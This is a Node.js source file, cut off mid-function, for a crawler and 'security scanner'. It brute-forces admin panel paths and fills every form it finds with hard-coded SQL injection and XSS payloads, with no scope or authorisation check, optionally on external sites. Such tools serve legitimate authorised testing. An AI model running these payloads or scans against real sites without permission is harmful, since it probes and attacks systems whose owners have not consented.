const https = require("https");
const http = require("http");
const { URL } = require("url");
const readline = require("readline");
const fs = require("fs");
const querystring = require("querystring");

class DeepSearch {
    constructor() {
        this.visited = new Set();
        this.results = [];
        this.adminPages = [];
        this.vulnerabilities = [];
        this.searchPattern = null;
        this.running = false;
        this.searchMode = "content";
        this.stats = {
            urlsVisited: 0,
            matchesFound: 0,
            adminPagesFound: 0,
            vulnerabilitiesFound: 0,
            formsScanned: 0,
            errorsCount: 0,
            startTime: null,
            bytesDownloaded: 0
        };
        this.config = {
            delay: 1000,
            maxDepth: null,
            maxResults: null,
            timeout: 10000,
            followExternalLinks: true,
            saveLogs: true,
            scanVulnerabilities: false
        };

        this.sqlPayloads = [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "admin' --",
            "admin' #",
            "' UNION SELECT NULL--",
            "1' AND '1'='1",
            "' OR 1=1--",
            '" OR "1"="1',
            "' OR 'a'='a",
            "') OR ('1'='1",
            "1' ORDER BY 1--",
            "' WAITFOR DELAY '0:0:5'--"
        ];

        this.xssPayloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg/onload=alert('XSS')>",
            "javascript:alert('XSS')",
            "<iframe src=javascript:alert('XSS')>",
            "<body onload=alert('XSS')>",
            "'\"><script>alert(String.fromCharCode(88,83,83))</script>",
            '<img src="x" onerror="alert(\'XSS\')">',
            "<input onfocus=alert('XSS') autofocus>",
            "<marquee onstart=alert('XSS')>"
        ];

        this.sqlErrorPatterns = [
            /sql syntax/i,
            /mysql_fetch/i,
            /mysqli/i,
            /postgresql/i,
            /ora-\d{5}/i,
            /microsoft sql/i,
            /odbc driver/i,
            /sqlstate/i,
            /unclosed quotation mark/i,
            /quoted string not properly terminated/i,
            /syntax error.*near/i
        ];

        this.adminPatterns = [
            "/admin",
            "/administrator",
            "/admin.php",
            "/admin.html",
            "/wp-admin",
            "/wp-login.php",
            "/login",
            "/login.php",
            "/signin",
            "/dashboard",
            "/cpanel",
            "/control",
            "/controlpanel",
            "/manager",
            "/management",
            "/backend",
            "/backoffice",
            "/admin/login",
            "/admin/dashboard",
            "/user/login",
            "/moderator",
            "/webmaster",
            "/adminarea",
            "/bb-admin",
            "/adminLogin",
            "/admin_area",
            "/panel-administracion",
            "/instadmin",
            "/memberadmin",
            "/administratorlogin",
            "/adm",
            "/account",
            "/admin/account.php",
            "/admin/index.php",
            "/admin/admin.php",
            "/admin_area/admin.php",
            "/admin_area/login.php",
            "/siteadmin/login.php",
            "/siteadmin/index.php",
            "/admin/home.php",
            "/adminpanel.php",
            "/admin1.php",
            "/admin2.php",
            "/yonetim.php",
            "/yonetici.php",
            "/moderator.php",
            "/webadmin.php",
            "/adminarea",
            "/admincontrol",
            "/admin/controlpanel",
            "/admin.asp",
            "/admin/admin-login.asp",
            "/admin-login.asp",
            "/adminpanel",
            "/webadmin",
            "/pages/admin/admin-login.php",
            "/admin/admin-login.php",
            "/admin-login.php"
        ];

        this.adminKeywords = [
            "admin",
            "login",
            "dashboard",
            "panel",
            "control",
            "manager",
            "backend",
            "cpanel",
            "administrator",
            "moderator",
            "authentication",
            "password",
            "username"
        ];
    }

    showBanner() {
        console.clear();
        console.log("\x1b[36m");
        console.log(
            "╔═══════════════════════════════════════════════════════════════════════╗"
        );
        console.log(
            "║                                                                       ║"
        );
        console.log(
            "║   ██████╗ ███████╗███████╗██████╗       ███████╗██████╗  ██████╗      ║"
        );
        console.log(
            "║   ██╔══██╗██╔════╝██╔════╝██╔══██╗      ██╔════╝██╔══██╗██╔════╝      ║"
        );
        console.log(
            "║   ██║  ██║█████╗  █████╗  ██████╔╝█████╗███████╗██████╔╝██║           ║"
        );
        console.log(
            "║   ██║  ██║██╔══╝  ██╔══╝  ██╔═══╝ ╚════╝╚════██║██╔══██╗██║           ║"
        );
        console.log(
            "║   ██████╔╝███████╗███████╗██║           ███████║██║  ██║╚██████╗      ║"
        );
        console.log(
            "║   ╚═════╝ ╚══════╝╚══════╝╚═╝           ╚══════╝╚═╝  ╚═╝ ╚═════╝      ║"
        );
        console.log(
            "║                                                                       ║"
        );
        console.log(
            "║           🔍 Advanced Web Crawler & Security Scanner                  ║"
        );
        console.log(
            "║                    v4.0.0 - Professional Edition                      ║"
        );
        console.log(
            "╚═══════════════════════════════════════════════════════════════════════╝"
        );
        console.log("\x1b[0m\n");
    }

    showPanel() {
        const modeColor =
            this.searchMode === "admin"
                ? "\x1b[31m"
                : this.searchMode === "vuln"
                ? "\x1b[35m"
                : "\x1b[33m";
        const modeText =
            this.searchMode === "admin"
                ? "ADMIN FINDER"
                : this.searchMode === "vuln"
                ? "VULN SCANNER"
                : this.searchMode === "both"
                ? "COMBINED MODE"
                : this.searchMode === "full"
                ? "FULL SECURITY"
                : "CONTENT SEARCH";

        console.log(
            "\x1b[35m╔═══════════════════════════════════════════════════════════════════════╗\x1b[0m"
        );
        console.log(
            `\x1b[35m║\x1b[0m                📊 STATISTICS - ${modeColor}${modeText.padEnd(
                35
            )}\x1b[0m\x1b[35m║\x1b[0m`
        );
        console.log(
            "\x1b[35m╠═══════════════════════════════════════════════════════════════════════╣\x1b[0m"
        );
        console.log(
            `\x1b[35m║\x1b[0m  🌐 URLs Visited      : \x1b[33m${this.stats.urlsVisited
                .toString()
                .padEnd(43)}\x1b[35m║\x1b[0m`
        );
        console.log(
            `\x1b[35m║\x1b[0m  🔐 Admin Pages       : \x1b[31m${this.stats.adminPagesFound
                .toString()
                .padEnd(43)}\x1b[35m║\x1b[0m`
        );
        console.log(
            `\x1b[35m║\x1b[0m  📋 Forms Scanned     : \x1b[36m${this.stats.formsScanned
                .toString()
                .padEnd(43)}\x1b[35m║\x1b[0m`
        );
        console.log(
            `\x1b[35m║\x1b[0m  🚨 Vulnerabilities   : \x1b[31m${this.stats.vulnerabilitiesFound
                .toString()
                .padEnd(43)}\x1b[35m║\x1b[0m`
        );
        console.log(
            `\x1b[35m║\x1b[0m  ✨ Matches Found     : \x1b[32m${this.stats.matchesFound
                .toString()
                .padEnd(43)}\x1b[35m║\x1b[0m`
        );
        console.log(
            `\x1b[35m║\x1b[0m  ❌ Errors            : \x1b[31m${this.stats.errorsCount
                .toString()
                .padEnd(43)}\x1b[35m║\x1b[0m`
        );
        console.log(
            `\x1b[35m║\x1b[0m  📦 Data Downloaded   : \x1b[36m${this.formatBytes(
                this.stats.bytesDownloaded
            ).padEnd(43)}\x1b[35m║\x1b[0m`
        );
        console.log(
            `\x1b[35m║\x1b[0m  ⏱️  Time Elapsed     : \x1b[37m${this.getElapsedTime().padEnd(
                43
            )}\x1b[35m║\x1b[0m`
        );
        console.log(
            "\x1b[35m╚═══════════════════════════════════════════════════════════════════════╝\x1b[0m\n"
        );
    }

    formatBytes(bytes) {
        if (bytes === 0) return "0 Bytes";
        const k = 1024;
        const sizes = ["Bytes", "KB", "MB", "GB"];
        const i = Math.floor(Math.log(bytes) / Math.log(k));
        return (
            Math.round((bytes / Math.pow(k, i)) * 100) / 100 + " " + sizes[i]
        );
    }

    getElapsedTime() {
        if (!this.stats.startTime) return "0s";
        const elapsed = Date.now() - this.stats.startTime;
        const seconds = Math.floor(elapsed / 1000);
        const minutes = Math.floor(seconds / 60);
        const hours = Math.floor(minutes / 60);

        if (hours > 0) return `${hours}h ${minutes % 60}m ${seconds % 60}s`;
        if (minutes > 0) return `${minutes}m ${seconds % 60}s`;
        return `${seconds}s`;
    }

    async prompt(question) {
        const rl = readline.createInterface({
            input: process.stdin,
            output: process.stdout
        });

        return new Promise(resolve => {
            rl.question(`\x1b[36m${question}\x1b[0m `, answer => {
                rl.close();
                resolve(answer);
            });
        });
    }

    async fetchURL(url, method = "GET", postData = null) {
        return new Promise((resolve, reject) => {
            try {
                const urlObj = new URL(url);
                const protocol = urlObj.protocol === "https:" ? https : http;

                const options = {
                    hostname: urlObj.hostname,
                    path: urlObj.pathname + urlObj.search,
                    method: method,
                    headers: {
                        "User-Agent":
                            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                        Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                        "Accept-Language": "en-US,en;q=0.5",
                        Connection: "keep-alive"
                    },
                    timeout: this.config.timeout
                };

                if (method === "POST" && postData) {
                    const data = querystring.stringify(postData);
                    options.headers["Content-Type"] =
                        "application/x-www-form-urlencoded";
                    options.headers["Content-Length"] = Buffer.byteLength(data);
                }

                const req = protocol.request(options, res => {
                    let data = "";
                    let size = 0;

                    res.on("data", chunk => {
                        data += chunk;
                        size += chunk.length;
                    });

                    res.on("end", () => {
                        this.stats.bytesDownloaded += size;
                        resolve({
                            url,
                            content: data,
                            statusCode: res.statusCode,
                            size,
                            headers: res.headers,
                            contentType: res.headers["content-type"] || ""
                        });
                    });
                });

                req.on("error", err => {
                    reject(err);
                });

                req.on("timeout", () => {
                    req.destroy();
                    reject(new Error("Request timeout"));
                });

                if (method === "POST" && postData) {
                    req.write(querystring.stringify(postData));
                }

                req.end();
            } catch (error) {
                reject(error);
            }
        });
    }

    extractForms(html, baseUrl) {
        const forms = [];
        const formRegex = /<form[\s\S]*?<\/form>/gi;
        const formMatches = html.match(formRegex);

        if (!formMatches) return forms;

        for (const formHtml of formMatches) {
            const form = {
                action: "",
                method: "GET",
                inputs: [],
                html: formHtml
            };

            const actionMatch = formHtml.match(/action=["']([^"']*)["']/i);
            if (actionMatch) {
                form.action = actionMatch[1];
                if (!form.action.startsWith("http")) {
                    form.action = new URL(form.action || baseUrl, baseUrl).href;
                }
            } else {
                form.action = baseUrl;
            }

            const methodMatch = formHtml.match(/method=["']([^"']*)["']/i);
            if (methodMatch) {
                form.method = methodMatch[1].toUpperCase();
            }

            const inputRegex = /<input[^>]*>/gi;
            const inputMatches = formHtml.match(inputRegex);

            if (inputMatches) {
                for (const inputHtml of inputMatches) {
                    const input = {
                        name: "",
                        type: "text",
                        value: ""
                    };

                    const nameMatch = inputHtml.match(/name=["']([^"']*)["']/i);
                    const typeMatch = inputHtml.match(/type=["']([^"']*)["']/i);
                    const valueMatch = inputHtml.match(
                        /value=["']([^"']*)["']/i
                    );

                    if (nameMatch) input.name = nameMatch[1];
                    if (typeMatch) input.type = typeMatch[1].toLowerCase();
                    if (valueMatch) input.value = valueMatch[1];

                    if (input.name) {
                        form.inputs.push(input);
                    }
                }
            }

            forms.push(form);
        }

        return forms;
    }

    async testSQLInjection(form, url) {
        const vulnerabilities = [];

        for (const payload of this.sqlPayloads.slice(0, 5)) {
            try {
                const testData = {};

                for (const input of form.inputs) {
                    if (input.type !== "submit" && input.type !== "button") {
                        testData[input.name] = payload;
                    }
                }

                this.log(
                    `   Testing SQL: ${payload.substring(0, 30)}...`,
                    "info"
                );

                const response = await this.fetchURL(
                    form.action,
                    form.method,
                    testData
                );

                for (const pattern of this.sqlErrorPatterns) {
                    if (pattern.test(response.content)) {
                        vulnerabilities.push({
                            type: "SQL Injection",
                            severity: "HIGH",
                            url: url,
                            formAction: form.action,
                            payload: payload,
                            evidence: response.content.match(pattern)[0],
                            description: "SQL error detected in response"
                        });

                        this.log(
                            `   🚨 SQL INJECTION FOUND! Error: ${
                                response.content.match(pattern)[0]
                            }`,
                            "error"
                        );
                        break;
                    }
                }

                if (payload.includes("WAITFOR DELAY")) {
                }

                await this.sleep(this.config.delay);
            } catch (error) {
            }
        }

        return vulnerabilities;
    }

    async testXSS(form, url) {
        const vulnerabilities = [];

        for (const payload of this.xssPayloads.slice(0, 5)) {
            try {
                const testData = {};

                for (const input of form.inputs) {
                    if (input.type !== "submit" && input.type !== "button") {
                        testData[input.name] = payload;
                    }
                }

                this.log(
                    `   Testing XSS: ${payload.substring(0, 30)}...`,
                    "info"
                );

                const response = await this.fetchURL(
                    form.action,
                    form.method,
                    testData
                );

                if (response.content.includes(payload)) {
                    vulnerabilities.push({
                        type: "Cross-Site Scripting (XSS)",
                        severity: "MEDIUM",
                        url: url,
                        formAction: form.action,
                        payload: payload,
                        evidence: "Payload reflected in response",
                        description: "User input not properly sanitized"
                    });

                    this.log(`   🚨 XSS VULNERABILITY FOUND!`, "error");
                    break;
                }

                await this.sleep(this.config.delay);
            } catch (error) {
            }
        }

        return vulnerabilities;
    }

    async scanFormsForVulnerabilities(url, content) {
        const forms = this.extractForms(content, url);

        if (forms.length === 0) return;

        this.log(`Found ${forms.length} form(s) on ${url}`, "info");
        this.stats.formsScanned += forms.length;

        for (const form of forms) {
            this.log(`Scanning form: ${form.action}`, "search");

            const sqlVulns = await this.testSQLInjection(form, url);
            if (sqlVulns.length > 0) {
                this.vulnerabilities.push(...sqlVulns);
                this.stats.vulnerabilitiesFound += sqlVulns.length;
            }

            const xssVulns = await this.testXSS(form, url);
            if (xssVulns.length > 0) {
                this.vulnerabilities.push(...xssVulns);
                this.stats.vulnerabilitiesFound += xssVulns.length;
            }
        }
    }

    extractLinks(html, baseUrl) {
        const links = new Set();
        const linkRegex = /<a\s+(?:[^>]*?\s+)?href=["']([^"']*)["']/gi;
        let match;

        while ((match = linkRegex.exec(html)) !== null) {
            try {
                const link = match[1];
                let fullUrl;

                if (link.startsWith("http://") || link.startsWith("https://")) {
                    fullUrl = link;
                } else if (link.startsWith("/")) {
                    const base = new URL(baseUrl);
                    fullUrl = `${base.protocol}//${base.host}${link}`;
                } else if (
                    link.startsWith("#") ||
                    link.startsWith("javascript:")
                ) {
                    continue;
                } else {
                    fullUrl = new URL(link, baseUrl).href;
                }

                if (!this.config.followExternalLinks) {
                    const baseHost = new URL(baseUrl).hostname;
                    const linkHost = new URL(fullUrl).hostname;
                    if (baseHost !== linkHost) continue;
                }

                links.add(fullUrl);
            } catch (e) {
            }
        }

        return Array.from(links);
    }

    checkAdminPage(url, content, statusCode, headers) {
        const urlLower = url.toLowerCase();
        const contentLower = content.toLowerCase();

        let isAdmin = false;
        let confidence = 0;
        let indicators = [];

        for (const pattern of this.adminPatterns) {
            if (urlLower.includes(pattern.toLowerCase())) {
                isAdmin = true;
                confidence += 20;
                indicators.push(`URL contains: ${pattern}`);
                break;
            }
        }

        let keywordMatches = 0;
        for (const keyword of this.adminKeywords) {
            if (contentLower.includes(keyword)) {
                keywordMatches++;
            }
        }

        if (keywordMatches >= 3) {
            isAdmin = true;
            confidence += keywordMatches * 5;
            indicators.push(`Found ${keywordMatches} admin keywords`);
        }

        if (
            contentLower.includes("<form") &&
            (contentLower.includes("password") ||
                contentLower.includes('type="password"'))
        ) {
            isAdmin = true;
            confidence += 30;
            indicators.push("Login form detected");
        }

        if (statusCode === 401 || statusCode === 403) {
            isAdmin = true;
            confidence += 25;
            indicators.push(`Auth required (Status ${statusCode})`);
        }

        if (headers["www-authenticate"]) {
            isAdmin = true;
            confidence += 25;
            indicators.push("WWW-Authenticate header present");
        }

        const adminElements = [
            "admin panel",
            "administration",
            "control panel",
            "dashboard",
            "admin area",
            "login required",
            "please login",
            "sign in",
            "authenticate"
        ];

        for (const element of adminElements) {
            if (contentLower.includes(element)) {
                isAdmin = true;
                confidence += 15;
                indicators.push(`Contains: "${element}"`);
                break;
            }
        }

        confidence = Math.min(confidence, 100);

        return {
            isAdmin,
            confidence,
            indicators,
            statusCode
        };
    }

    async scanAdminPaths(baseUrl) {
        const urlObj = new URL(baseUrl);
        const baseHost = `${urlObj.protocol}//${urlObj.host}`;

        this.log(`Starting admin path scan on ${baseHost}`, "search");

        for (const path of this.adminPatterns) {
            if (!this.running) break;

            const testUrl = baseHost + path;

            if (this.visited.has(testUrl)) continue;

            this.visited.add(testUrl);
            this.stats.urlsVisited++;

            try {
                const { content, statusCode, size, headers } =
                    await this.fetchURL(testUrl);

                const adminCheck = this.checkAdminPage(
                    testUrl,
                    content,
                    statusCode,
                    headers
                );

                if (adminCheck.isAdmin) {
                    this.stats.adminPagesFound++;
                    this.adminPages.push({
                        url: testUrl,
                        confidence: adminCheck.confidence,
                        indicators: adminCheck.indicators,
                        statusCode: statusCode,
                        size: size,
                        timestamp: new Date().toISOString()
                    });

                    this.log(
                        `🔐 ADMIN PAGE FOUND! ${testUrl} (${adminCheck.confidence}%)`,
                        "found"
                    );

                    if (this.config.scanVulnerabilities) {
                        await this.scanFormsForVulnerabilities(
                            testUrl,
                            content
                        );
                    }
                }

                await this.sleep(this.config.delay);
            } catch (error) {
                if (!error.message.includes("404")) {
                    this.stats.errorsCount++;
                }
            }

            if (this.stats.urlsVisited % 10 === 0) {
                console.log("");
                this.showPanel();
            }
        }
    }

    searchInContent(content, pattern) {
        const results = [];
        const lines = content.split("\n");

        for (let i = 0; i < lines.length; i++) {
            const matches = lines[i].match(pattern);
            if (matches) {
                results.push({
                    line: i + 1,
                    content: lines[i].trim().substring(0, 200),
                    matchCount: matches.length,
                    context: this.getContext(lines, i, 2)
                });
            }
        }

        return results;
    }

    getContext(lines, index, contextSize) {
        const start = Math.max(0, index - contextSize);
        const end = Math.min(lines.length, index + contextSize + 1);
        return lines.slice(start, end).map((line, i) => ({
            line: start + i + 1,
            content: line.trim().substring(0, 150),
            isMatch: start + i === index
        }));
    }

    sleep(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }

    log(message, type = "info") {
        const icons = {
            info: "ℹ️",
            success: "✅",
            error: "❌",
            warning: "⚠️",
            search: "🔍",
            link: "🔗",
            found: "🎯"
        };

        const colors = {
            info: "\x1b[36m",
            success: "\x1b[32m",
            error: "\x1b[31m",
            warning: "\x1b[33m",
            search: "\x1b[35m",
            link: "\x1b[34m",
            found: "\x1b[32m"
        };

        const icon = icons[type] || "•";
        const color = colors[type] || "\x1b[37m";
        const timestamp = new Date().toLocaleTimeString();

        console.log(`${color}[${timestamp}] ${icon} ${message}\x1b[0m`);

        if (this.config.saveLogs) {
            fs.appendFileSync("deep-search.log", `[${timestamp}] ${message}\n`);
        }
    }

    async search(startUrl, searchTerm, depth = 0) {
        if (!this.running) return;
        if (this.visited.has(startUrl)) return;

        this.visited.add(startUrl);
        this.stats.urlsVisited++;

        this.log(`Depth ${depth} | Scanning: ${startUrl}`, "search");

        try {
            const { content, statusCode, size, headers } =
                await this.fetchURL(startUrl);

            if (statusCode !== 200) {
                this.log(`Status ${statusCode} - Skipping`, "warning");
                this.stats.errorsCount++;
                return;
            }

            const adminCheck = this.checkAdminPage(
                startUrl,
                content,
                statusCode,
                headers
            );
            if (adminCheck.isAdmin && adminCheck.confidence > 50) {
                this.stats.adminPagesFound++;
                this.adminPages.push({
                    url: startUrl,
                    confidence: adminCheck.confidence,
                    indicators: adminCheck.indicators,
                    statusCode: statusCode,
                    size: size,
                    timestamp: new Date().toISOString()
                });
                this.log(`🔐 Admin page detected: ${startUrl}`, "found");
            }

            if (this.config.scanVulnerabilities) {
                await this.scanFormsForVulnerabilities(startUrl, content);
            }

            const matches = this.searchInContent(content, this.searchPattern);

            if (matches.length > 0) {
                this.stats.matchesFound += matches.length;
                this.results.push({
                    url: startUrl,
                    depth: depth,
                    matches: matches,
                    timestamp: new Date().toISOString(),
                    size: size
                });
                this.log(`Found ${matches.length} match(es)`, "found");
            }

            const links = this.extractLinks(content, startUrl);
            this.log(`Discovered ${links.length} links`, "link");

            if (this.stats.urlsVisited % 5 === 0) {
                console.log("");
                this.showPanel();
            }

            for (const link of links) {
                if (!this.running) break;
                await this.sleep(this.config.delay);
                await this.search(link, searchTerm, depth + 1);
            }
        } catch (error) {
            this.stats.errorsCount++;
            this.log(`Error: ${error.message}`, "error");
        }
    }

    async start() {
        this.showBanner();

        console.log("\x1b[33m⚙️  Configuration Setup\x1b[0m\n");

        console.log(
            "\x1b[36m┌─────────────────────────────────────────────────┐\x1b[0m"
        );
        console.log(
            "\x1b[36m│           🔍 SELECT SEARCH MODE                 │\x1b[0m"
        );
        console.log(
            "\x1b[36m├─────────────────────────────────────────────────┤\x1b[0m"
        );
        console.log(
            "\x1b[36m│  1. Content Search (Regular)                    │\x1b[0m"
        );
        console.log(
            "\x1b[36m│  2. Admin Panel Finder 🔐                       │\x1b[0m"
        );
        console.log(
            "\x1b[36m│  3. Vulnerability Scanner 🚨                    │\x1b[0m"
        );
        console.log(
            "\x1b[36m│  4. Admin + Vulnerability Scan                  │\x1b[0m"
        );
        console.log(
            "\x1b[36m│  5. Full Security Audit (All Features) 🔥       │\x1b[0m"
        );
        console.log(
            "\x1b[36m└─────────────────────────────────────────────────┘\x1b[0m\n"
        );

        const mode = (await this.prompt("Select mode (1/2/3/4/5) [1]:")) || "1";

        const startUrl = await this.prompt("🌐 Enter start URL:");

        let searchTerm = "";
        if (mode === "1" || mode === "5") {
            searchTerm =
                (await this.prompt(
                    "🔍 Enter search term (regex) [optional]:"
                )) || ".*";
        }

        const delay =
            (await this.prompt("⏱️  Delay between requests (ms) [1000]:")) ||
            "1000";
        const followExternal =
            (await this.prompt("🌍 Follow external links? (y/n) [n]:")) || "n";
        const timeout =
            (await this.prompt("⏳ Request timeout (ms) [10000]:")) || "10000";

        this.config.delay = parseInt(delay);
        this.config.timeout = parseInt(timeout);
        this.config.followExternalLinks = followExternal.toLowerCase() === "y";

        if (mode === "2") {
            this.searchMode = "admin";
            this.config.scanVulnerabilities = false;
            console.log("\n\x1b[31m🔐 Starting Admin Panel Finder...\x1b[0m\n");
        } else if (mode === "3") {
            this.searchMode = "vuln";
            this.config.scanVulnerabilities = true;
            console.log(
                "\n\x1b[35m🚨 Starting Vulnerability Scanner...\x1b[0m\n"
            );
        } else if (mode === "4") {
            this.searchMode = "both";
            this.config.scanVulnerabilities = true;
            console.log(
                "\n\x1b[33m🔐 Starting Admin Finder + Vulnerability Scan...\x1b[0m\n"
            );
        } else if (mode === "5") {
            this.searchMode = "full";
            this.config.scanVulnerabilities = true;
            console.log(
                "\n\x1b[32m🔥 Starting FULL SECURITY AUDIT...\x1b[0m\n"
            );
        } else {
            this.searchMode = "content";
            this.config.scanVulnerabilities = false;
            console.log("\n\x1b[32m✨ Starting Content Search...\x1b[0m\n");
        }

        this.searchPattern = searchTerm ? new RegExp(searchTerm, "gi") : /.*/;
        this.visited.clear();
        this.results = [];
        this.adminPages = [];
        this.vulnerabilities = [];
        this.running = true;
        this.stats.startTime = Date.now();
        this.stats.urlsVisited = 0;
        this.stats.matchesFound = 0;
        this.stats.adminPagesFound = 0;
        this.stats.vulnerabilitiesFound = 0;
        this.stats.formsScanned = 0;
        this.stats.errorsCount = 0;
        this.stats.bytesDownloaded = 0;

        if (this.config.saveLogs) {
            fs.writeFileSync(
                "deep-search.log",
                `=== Deep Search Started at ${new Date().toISOString()} ===\nMode: ${
                    this.searchMode
                }\n`
            );
        }

        if (mode === "2") {
            await this.scanAdminPaths(startUrl);
        } else if (mode === "3") {
            await this.search(startUrl, searchTerm);
        } else if (mode === "4") {
            await this.scanAdminPaths(startUrl);
            await this.search(startUrl, searchTerm);
        } else if (mode === "5") {
            await this.scanAdminPaths(startUrl);
            await this.search(startUrl, searchTerm);
        } else {
            await this.search(startUrl, searchTerm);
        }

        console.log("\n\x1b[32m✅ Search Complete!\x1b[0m\n");
        this.showPanel();
        this.displayResults();
        this.exportResults();
    }

    displayResults() {
        if (this.vulnerabilities.length > 0) {
            console.log(
                "\x1b[31m╔═══════════════════════════════════════════════════════════════════════╗\x1b[0m"
            );
            console.log(
                "\x1b[31m║\x1b[0m                    🚨 VULNERABILITIES DISCOVERED                       \x1b[31m║\x1b[0m"
            );
            console.log(
                "\x1b[31m╚═══════════════════════════════════════════════════════════════════════╝\x1b[0m\n"
            );

            const sqlVulns = this.vulnerabilities.filter(
                v => v.type === "SQL Injection"
            );
            const xssVulns = this.vulnerabilities.filter(v =>
                v.type.includes("XSS")
            );

            if (sqlVulns.length > 0) {
                console.log(
                    "\x1b[31m🔥 SQL INJECTION VULNERABILITIES:\x1b[0m\n"
                );
                sqlVulns.forEach((vuln, index) => {
                    console.log(`\x1b[33m${index + 1}. ${vuln.url}\x1b[0m`);
                    console.log(`   \x1b[31mSeverity: ${vuln.severity}\x1b[0m`);
                    console.log(`   Form Action: ${vuln.formAction}`);
                    console.log(`   Payload: \x1b[36m${vuln.payload}\x1b[0m`);
                    console.log(`   Evidence: \x1b[33m${vuln.evidence}\x1b[0m`);
                    console.log(`   Description: ${vuln.description}\n`);
                });
            }

            if (xssVulns.length > 0) {
                console.log("\x1b[35m🔥 XSS VULNERABILITIES:\x1b[0m\n");
                xssVulns.forEach((vuln, index) => {
                    console.log(`\x1b[33m${index + 1}. ${vuln.url}\x1b[0m`);
                    console.log(`   \x1b[35mSeverity: ${vuln.severity}\x1b[0m`);
                    console.log(`   Form Action: ${vuln.formAction}`);
                    console.log(
                        `   Payload: \x1b[36m${vuln.payload.substring(
                            0,
                            50
                        )}...\x1b[0m`
                    );
                    console.log(`   Description: ${vuln.description}\n`);
                });
            }
        }

        if (this.adminPages.length > 0) {
            console.log(
                "\x1b[31m╔═══════════════════════════════════════════════════════════════════════╗\x1b[0m"
            );
            console.log(
                "\x1b[31m║\x1b[0m                    🔐 ADMIN PANELS DISCOVERED                          \x1b[31m║\x1b[0m"
            );
            console.log(
                "\x1b[31m╚═══════════════════════════════════════════════════════════════════════╝\x1b[0m\n"
            );

            this.adminPages
                .sort((a, b) => b.confidence - a.confidence)
                .slice(0, 20)
                .forEach((admin, index) => {
                    const confidenceColor =
                        admin.confidence >= 70
                            ? "\x1b[31m"
                            : admin.confidence >= 50
                            ? "\x1b[33m"
                            : "\x1b[37m";
                    console.log(`\x1b[33m${index + 1}. 🔐 ${admin.url}\x1b[0m`);
                    console.log(
                        `   ${confidenceColor}Confidence: ${
                            admin.confidence
                        }%\x1b[0m | Status: ${
                            admin.statusCode
                        } | Size: ${this.formatBytes(admin.size)}`
                    );
                    console.log(`   \x1b[36mIndicators:\x1b[0m`);
                    admin.indicators.forEach(ind => {
                        console.log(`   \x1b[32m  ✓\x1b[0m ${ind}`);
                    });
                    console.log("");
                });

            if (this.adminPages.length > 20) {
                console.log(
                    `\x1b[31m... and ${
                        this.adminPages.length - 20
                    } more admin pages\x1b[0m\n`
                );
            }
        }

        if (this.results.length > 0) {
            console.log(
                "\x1b[36m╔═══════════════════════════════════════════════════════════════════════╗\x1b[0m"
            );
            console.log(
                "\x1b[36m║\x1b[0m                        📋 CONTENT SEARCH RESULTS                        \x1b[36m║\x1b[0m"
            );
            console.log(
                "\x1b[36m╚═══════════════════════════════════════════════════════════════════════╝\x1b[0m\n"
            );

            this.results.slice(0, 10).forEach((result, index) => {
                console.log(`\x1b[33m${index + 1}. 🌐 ${result.url}\x1b[0m`);
                console.log(
                    `   📊 Depth: ${result.depth} | Matches: ${
                        result.matches.length
                    } | Size: ${this.formatBytes(result.size)}`
                );

                result.matches.slice(0, 2).forEach(match => {
                    console.log(
                        `   \x1b[32m➜ Line ${
                            match.line
                        }:\x1b[0m ${match.content.substring(0, 80)}...`
                    );
                });
                console.log("");
            });

            if (this.results.length > 10) {
                console.log(
                    `\x1b[36m... and ${
                        this.results.length - 10
                    } more results\x1b[0m\n`
                );
            }
        }

        if (this.config.scanVulnerabilities) {
            console.log(
                "\x1b[35m╔═══════════════════════════════════════════════════════════════════════╗\x1b[0m"
            );
            console.log(
                "\x1b[35m║\x1b[0m                        🛡️  SECURITY SUMMARY                             \x1b[35m║\x1b[0m"
            );
            console.log(
                "\x1b[35m╠═══════════════════════════════════════════════════════════════════════╣\x1b[0m"
            );

            const sqlCount = this.vulnerabilities.filter(
                v => v.type === "SQL Injection"
            ).length;
            const xssCount = this.vulnerabilities.filter(v =>
                v.type.includes("XSS")
            ).length;

            console.log(
                `\x1b[35m║\x1b[0m  🔍 Forms Scanned     : \x1b[36m${this.stats.formsScanned
                    .toString()
                    .padEnd(43)}\x1b[35m║\x1b[0m`
            );
            console.log(
                `\x1b[35m║\x1b[0m  🚨 Total Vulns       : \x1b[31m${this.stats.vulnerabilitiesFound
                    .toString()
                    .padEnd(43)}\x1b[35m║\x1b[0m`
            );
            console.log(
                `\x1b[35m║\x1b[0m  💉 SQL Injections    : \x1b[31m${sqlCount
                    .toString()
                    .padEnd(43)}\x1b[35m║\x1b[0m`
            );
            console.log(
                `\x1b[35m║\x1b[0m  ⚡ XSS Vulns         : \x1b[33m${xssCount
                    .toString()
                    .padEnd(43)}\x1b[35m║\x1b[0m`
            );

            if (this.stats.vulnerabilitiesFound === 0) {
                console.log(
                    `\x1b[35m║\x1b[0m  \x1b[32m✅ No vulnerabilities found - Good security posture!\x1b[0m              \x1b[35m║\x1b[0m`
                );
            } else {
                console.log(
                    `\x1b[35m║\x1b[0m  \x1b[31m⚠️  ACTION REQUIRED: Fix vulnerabilities immediately!\x1b[0m           \x1b[35m║\x1b[0m`
                );
            }

            console.log(
                "\x1b[35m╚═══════════════════════════════════════════════════════════════════════╝\x1b[0m\n"
            );
        }
    }

    exportResults() {
        const timestamp = Date.now();

        const output = {
            metadata: {
                searchMode: this.searchMode,
                totalUrls: this.stats.urlsVisited,
                totalMatches: this.stats.matchesFound,
                totalAdminPages: this.stats.adminPagesFound,
                totalVulnerabilities: this.stats.vulnerabilitiesFound,
                formsScanned: this.stats.formsScanned,
                totalErrors: this.stats.errorsCount,
                bytesDownloaded: this.stats.bytesDownloaded,
                timeElapsed: this.getElapsedTime(),
                searchDate: new Date().toISOString(),
                config: this.config
            },
            vulnerabilities: this.vulnerabilities,
            adminPages: this.adminPages,
            contentResults: this.results
        };

        const filename = `search-results-${timestamp}.json`;
        fs.writeFileSync(filename, JSON.stringify(output, null, 2));
        console.log(`\x1b[32m✅ Full results exported to ${filename}\x1b[0m`);

        if (this.vulnerabilities.length > 0) {
            const vulnFilename = `vulnerabilities-${timestamp}.json`;
            const vulnReport = {
                summary: {
